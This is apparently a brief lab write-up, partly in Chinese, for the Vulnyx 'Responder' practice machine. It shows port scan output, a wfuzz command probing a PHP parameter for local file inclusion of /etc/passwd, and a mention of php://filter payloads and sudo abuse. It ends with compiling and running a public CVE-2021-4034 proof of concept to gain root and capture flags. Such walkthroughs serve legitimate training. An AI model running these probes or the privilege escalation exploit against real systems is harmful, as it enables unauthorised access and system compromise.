---
date: 2024-10-27T23:16:13+08:00
title : 'Vulnyx-Responder'
categories:
  - Target Machine
tags:
  - vulnyx
---

```text
PORT   STATE    SERVICE VERSION
22/tcp filtered ssh
80/tcp open     http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Site doesn't have a title (text/html).

$ wfuzz -c --hc=404 --hw=0 -u 'http://192.168.31.231/filemanager.php?FUZZ=/etc/passwd' -w /usr/share/wordlists/dirb/common.txt =====================================================================
ID           Response   Lines    Word       Chars       Payload
=====================================================================

000003267:   302        27 L     39 W       1430 Ch     "random"
```

利用php://filter= 来构造payload

之后sudo -l GTFObins 提权

```text
rohit@MiWiFi-RD04-srv:~$ cat user.txt
38ea4aa29dd3f88ad4b800af12ea42cb
```

CVE-2021-4034 提权

```text
https://github.com/arthepsy/CVE-2021-4034
```

放在机器上编译运行

```text
rohit@MiWiFi-RD04-srv:~$ gcc cve-2021-4034-poc.c -o cve-2021-4034-poc
rohit@MiWiFi-RD04-srv:~$ ./cve-2021-4034-poc

root@MiWiFi-RD04-srv:/root# id
uid=0(root) gid=0(root) groups=0(root),1002(rohit)

root@MiWiFi-RD04-srv:/root# cat root.txt
2df90c7733e54427419eee2134ebde5e
```
